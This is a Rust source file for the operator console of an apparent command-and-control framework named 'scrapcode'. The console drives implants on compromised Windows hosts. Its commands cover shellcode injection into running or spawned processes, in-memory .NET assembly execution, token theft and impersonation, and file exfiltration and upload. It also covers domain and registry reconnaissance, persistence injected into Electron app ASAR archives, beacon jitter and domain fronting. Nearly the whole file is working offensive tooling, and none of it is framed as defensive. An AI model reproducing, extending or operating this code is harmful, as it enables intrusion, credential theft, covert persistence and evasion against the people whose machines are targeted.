use crate::AppState;
use colored::Colorize;
use shared::protocol::{Task, TaskOp};
use std::sync::Arc;

/// Operator CLI — interact with sessions, queue tasks, view results.
pub async fn run(state: Arc<AppState>) {
    let mut rl = rustyline::DefaultEditor::new().expect("readline init");
    let mut active_session: Option<String> = None;

    loop {
        let prompt = match &active_session {
            Some(id) => format!("{} {} ", format!("scrapcode({})", &id[..8]).red().bold(), "»".bold()),
            None => format!("{} {} ", "scrapcode".red().bold(), "»".bold()),
        };

        let line = match rl.readline(&prompt) {
            Ok(l) => l,
            Err(rustyline::error::ReadlineError::Interrupted | rustyline::error::ReadlineError::Eof) => {
                println!("[*] Exiting operator console.");
                break;
            }
            Err(e) => {
                eprintln!("readline error: {e}");
                break;
            }
        };

        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let _ = rl.add_history_entry(line);

        let parts: Vec<&str> = line.splitn(3, ' ').collect();
        let cmd = parts[0].to_lowercase();
        let arg1 = parts.get(1).copied().unwrap_or("");
        let arg2 = parts.get(2).copied().unwrap_or("");

        match cmd.as_str() {
            "help" | "?" => print_help(),

            "sessions" | "ls" => {
                let sessions = state.sessions.read().await;
                if sessions.sessions.is_empty() {
                    println!("  (no sessions)");
                } else {
                    for s in sessions.sessions.values() {
                        println!("  {}", s.summary());
                    }
                }
            }

            "use" | "interact" => {
                if arg1.is_empty() {
                    println!("  usage: use <session-id-prefix>");
                    continue;
                }
                let sessions = state.sessions.read().await;
                if sessions.get(arg1).is_some() {
                    // Find the full ID
                    let full_id = sessions
                        .sessions
                        .keys()
                        .find(|k| k.starts_with(arg1))
                        .cloned()
                        .unwrap_or_else(|| arg1.to_string());
                    drop(sessions);
                    active_session = Some(full_id.clone());
                    println!("  [*] Interacting with {}", &full_id[..8]);
                } else {
                    println!("  [-] Session not found: {arg1}");
                }
            }

            "back" => {
                active_session = None;
                println!("  [*] Deselected session");
            }

            "sitrep" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::SitRep).await;
                } else {
                    println!("  [-] No active session. Use 'use <id>' first.");
                }
            }

            "ls-dir" | "dir" => {
                if let Some(ref sid) = active_session {
                    let path = if arg1.is_empty() { "." } else { arg1 };
                    queue_task(&state, sid, TaskOp::ListDir { path: path.into() }).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "download" | "dl" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: download <remote-path>");
                    } else {
                        queue_task(&state, sid, TaskOp::Download { path: arg1.into() }).await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "upload" | "ul" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() || arg2.is_empty() {
                        println!("  usage: upload <remote-path> <local-path>");
                    } else {
                        // Read local file and base64 encode
                        match std::fs::read(arg2) {
                            Ok(data) => {
                                let b64 = base64::Engine::encode(
                                    &base64::engine::general_purpose::STANDARD,
                                    &data,
                                );
                                queue_task(
                                    &state,
                                    sid,
                                    TaskOp::Upload {
                                        path: arg1.into(),
                                        data: b64,
                                    },
                                )
                                .await;
                            }
                            Err(e) => println!("  [-] Can't read local file: {e}"),
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "ps" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::ListProcesses).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "netstat" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::ListConnections).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "env" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::EnvVars).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "whoami" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::Whoami).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "domain" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::DomainInfo).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "reg" => {
                if let Some(ref sid) = active_session {
                    // reg HKLM Software\Microsoft\Windows\CurrentVersion [ValueName]
                    if arg1.is_empty() || arg2.is_empty() {
                        println!("  usage: reg <HKLM|HKCU|...> <path> [value]");
                    } else {
                        let parts2: Vec<&str> = arg2.splitn(2, ' ').collect();
                        let path = parts2[0].to_string();
                        let value = parts2.get(1).map(|v| v.to_string());
                        queue_task(
                            &state,
                            sid,
                            TaskOp::RegQuery {
                                hive: arg1.into(),
                                path,
                                value,
                            },
                        )
                        .await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "sleep" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: sleep <seconds> [jitter 0.0-1.0]");
                    } else {
                        let interval: u64 = arg1.parse().unwrap_or(10);
                        let jitter: f64 = if arg2.is_empty() {
                            0.2
                        } else {
                            arg2.parse().unwrap_or(0.2)
                        };
                        queue_task(
                            &state,
                            sid,
                            TaskOp::Sleep {
                                interval_secs: interval,
                                jitter,
                            },
                        )
                        .await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "electron-scan" | "escan" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::ElectronScan).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "electron-exec" | "eexec" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() || arg2.is_empty() {
                        println!("  usage: electron-exec <electron-exe-path> <js-code>");
                        println!("  example: electron-exec \"C:\\Users\\user\\AppData\\Local\\slack\\slack.exe\" \"console.log(require('os').hostname())\"");
                    } else {
                        queue_task(
                            &state,
                            sid,
                            TaskOp::ElectronExec {
                                exe_path: arg1.into(),
                                js_payload: arg2.into(),
                            },
                        )
                        .await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "electron-inject" | "einject" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: electron-inject <app-version-dir>");
                        println!("  example: electron-inject \"C:\\Users\\user\\AppData\\Local\\slack\\app-4.39.95\"");
                    } else {
                        queue_task(
                            &state,
                            sid,
                            TaskOp::ElectronInject { app_dir: arg1.into() },
                        )
                        .await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "electron-remove" | "eremove" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: electron-remove <app-version-dir>");
                    } else {
                        queue_task(
                            &state,
                            sid,
                            TaskOp::ElectronRemove { app_dir: arg1.into() },
                        )
                        .await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "bof" | "inline-execute" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: bof <path-to-.o-file> [args-file]");
                        println!("  example: bof /tmp/whoami.x64.o");
                    } else {
                        match std::fs::read(arg1) {
                            Ok(data) => {
                                let b64_bof = base64::Engine::encode(
                                    &base64::engine::general_purpose::STANDARD,
                                    &data,
                                );
                                let b64_args = if !arg2.is_empty() {
                                    match std::fs::read(arg2) {
                                        Ok(a) => base64::Engine::encode(
                                            &base64::engine::general_purpose::STANDARD,
                                            &a,
                                        ),
                                        Err(e) => {
                                            println!("  [-] Can't read args file: {e}");
                                            continue;
                                        }
                                    }
                                } else {
                                    String::new()
                                };
                                queue_task(
                                    &state,
                                    sid,
                                    TaskOp::RunBof {
                                        bof_data: b64_bof,
                                        args: b64_args,
                                    },
                                )
                                .await;
                            }
                            Err(e) => println!("  [-] Can't read BOF file: {e}"),
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "shinject" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() || arg2.is_empty() {
                        println!("  usage: shinject <pid> <shellcode-file>");
                    } else {
                        let pid: u32 = match arg1.parse() {
                            Ok(p) => p,
                            Err(_) => { println!("  [-] Invalid PID"); continue; }
                        };
                        match std::fs::read(arg2) {
                            Ok(data) => {
                                let b64 = base64::Engine::encode(
                                    &base64::engine::general_purpose::STANDARD, &data,
                                );
                                queue_task(&state, sid, TaskOp::Shinject { shellcode: b64, pid }).await;
                            }
                            Err(e) => println!("  [-] Can't read shellcode file: {e}"),
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "spawn-inject" | "spinject" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: spawn-inject <shellcode-file> [target-exe]");
                        println!("  default target: C:\\Windows\\System32\\RuntimeBroker.exe");
                    } else {
                        match std::fs::read(arg1) {
                            Ok(data) => {
                                let b64 = base64::Engine::encode(
                                    &base64::engine::general_purpose::STANDARD, &data,
                                );
                                let target = if arg2.is_empty() { String::new() } else { arg2.into() };
                                queue_task(&state, sid, TaskOp::SpawnInject { shellcode: b64, target }).await;
                            }
                            Err(e) => println!("  [-] Can't read shellcode file: {e}"),
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "execute-assembly" | "ea" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: execute-assembly <assembly-file> [args]");
                    } else {
                        match std::fs::read(arg1) {
                            Ok(data) => {
                                let b64 = base64::Engine::encode(
                                    &base64::engine::general_purpose::STANDARD, &data,
                                );
                                let args = if arg2.is_empty() { String::new() } else { arg2.into() };
                                queue_task(
                                    &state, sid,
                                    TaskOp::ExecuteAssembly {
                                        assembly: b64,
                                        args,
                                        runtime: String::new(),
                                    },
                                ).await;
                            }
                            Err(e) => println!("  [-] Can't read assembly file: {e}"),
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "steal-token" | "steal" => {
                if let Some(ref sid) = active_session {
                    if arg1.is_empty() {
                        println!("  usage: steal-token <pid>");
                    } else {
                        let pid: u32 = match arg1.parse() {
                            Ok(p) => p,
                            Err(_) => { println!("  [-] Invalid PID"); continue; }
                        };
                        queue_task(&state, sid, TaskOp::StealToken { pid }).await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "make-token" | "runas" => {
                if let Some(ref sid) = active_session {
                    // make-token DOMAIN\user password
                    if arg1.is_empty() || arg2.is_empty() {
                        println!("  usage: make-token <DOMAIN\\user> <password>");
                    } else {
                        let (domain, user) = if let Some(pos) = arg1.find('\\') {
                            (arg1[..pos].to_string(), arg1[pos+1..].to_string())
                        } else {
                            (".".to_string(), arg1.to_string())
                        };
                        queue_task(
                            &state, sid,
                            TaskOp::MakeToken { domain, user, password: arg2.into() },
                        ).await;
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "rev2self" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::Rev2Self).await;
                } else {
                    println!("  [-] No active session.");
                }
            }

            "exit-implant" | "kill" => {
                if let Some(ref sid) = active_session {
                    queue_task(&state, sid, TaskOp::Exit).await;
                    println!("  [!] Exit task queued — implant will die on next check-in");
                } else {
                    println!("  [-] No active session.");
                }
            }

            "results" | "output" => {
                if let Some(ref sid) = active_session {
                    let sessions = state.sessions.read().await;
                    if let Some(session) = sessions.get(sid) {
                        if session.task_results.is_empty() {
                            println!("  (no results yet)");
                        } else {
                            for tr in &session.task_results {
                                let r = &tr.result;
                                let status = if r.success {
                                    "OK".green().to_string()
                                } else {
                                    "FAIL".red().to_string()
                                };
                                println!(
                                    "  ── task {} [{}] ({}) ──\n{}",
                                    &r.task_id[..8],
                                    status,
                                    tr.received_at.format("%H:%M:%S"),
                                    r.output
                                );
                            }
                        }
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "clear-results" => {
                if let Some(ref sid) = active_session {
                    let mut sessions = state.sessions.write().await;
                    if let Some(session) = sessions.get_mut(sid) {
                        session.task_results.clear();
                        println!("  [*] Results cleared");
                    }
                } else {
                    println!("  [-] No active session.");
                }
            }

            "profile" => {
                let p = &state.profile;
                println!("  Profile:        {}", p.name);
                println!("  Beacon URI:     {}", p.beacon_uri);
                println!("  Method:         {}", p.method);
                println!("  Content-Type:   {}", p.content_type);
                if let Some(ref host) = p.host_header {
                    println!("  Host override:  {host} (domain fronting)");
                }
                for (k, v) in &p.headers {
                    println!("  Header:         {k}: {v}");
                }
            }

            "quit" | "exit" => {
                println!("[*] Shutting down.");
                std::process::exit(0);
            }

            _ => {
                println!("  [-] Unknown command: {cmd}. Type 'help' for commands.");
            }
        }
    }
}

async fn queue_task(state: &AppState, session_id: &str, op: TaskOp) {
    let task = Task::new(op);
    let tid = task.id.clone();
    let mut sessions = state.sessions.write().await;
    if let Some(session) = sessions.get_mut(session_id) {
        session.queue_task(task);
        println!(
            "  [+] Task {} queued — will deliver on next check-in",
            &tid[..8]
        );
    } else {
        println!("  [-] Session not found");
    }
}

fn print_help() {
    println!(
        r#"
  {} — Operator Commands
  ──────────────────────────────────────────────
  sessions / ls         List active implant sessions
  use <id>              Select a session to interact with
  back                  Deselect current session

  {} (require active session)
  sitrep                Re-collect full host info
  whoami                Token info, privileges, groups
  ps                    List running processes
  netstat               List network connections
  env                   Dump environment variables
  domain                Domain/AD recon
  ls-dir <path>         List directory contents
  download <path>       Download file from target
  upload <rpath> <lpath> Upload file to target
  reg <hive> <path> [val] Query registry
  sleep <secs> [jitter]  Change beacon interval
  bof <file> [args]      Execute a Beacon Object File (COFF .o)

  {} (post-exploitation)
  shinject <pid> <file>       Inject shellcode into existing PID
  spawn-inject <file> [exe]   Spawn + inject (default RuntimeBroker.exe)
  execute-assembly <file> [a] In-memory .NET assembly execution
  steal-token <pid>           Steal and impersonate process token
  make-token <DOM\\user> <pw>  Create token (network logon / runas /netonly)
  rev2self                    Drop impersonation, revert to original token

  {} (Electron app abuse)
  electron-scan / escan   Find Electron apps on target
  electron-exec <exe> <js> Run JS through trusted Electron binary
  electron-inject <dir>   Inject persistence into Electron ASAR
  electron-remove <dir>   Remove ASAR injection

  results               View task output
  clear-results         Clear stored results
  exit-implant / kill   Self-destruct + clean up the implant

  profile               Show active malleable C2 profile
  quit / exit           Shut down server
"#,
        "SCRAPCODE".red().bold(),
        "Session Commands".bold(),
        "Post-Exploitation".bold(),
        "Electron".bold()
    );
}
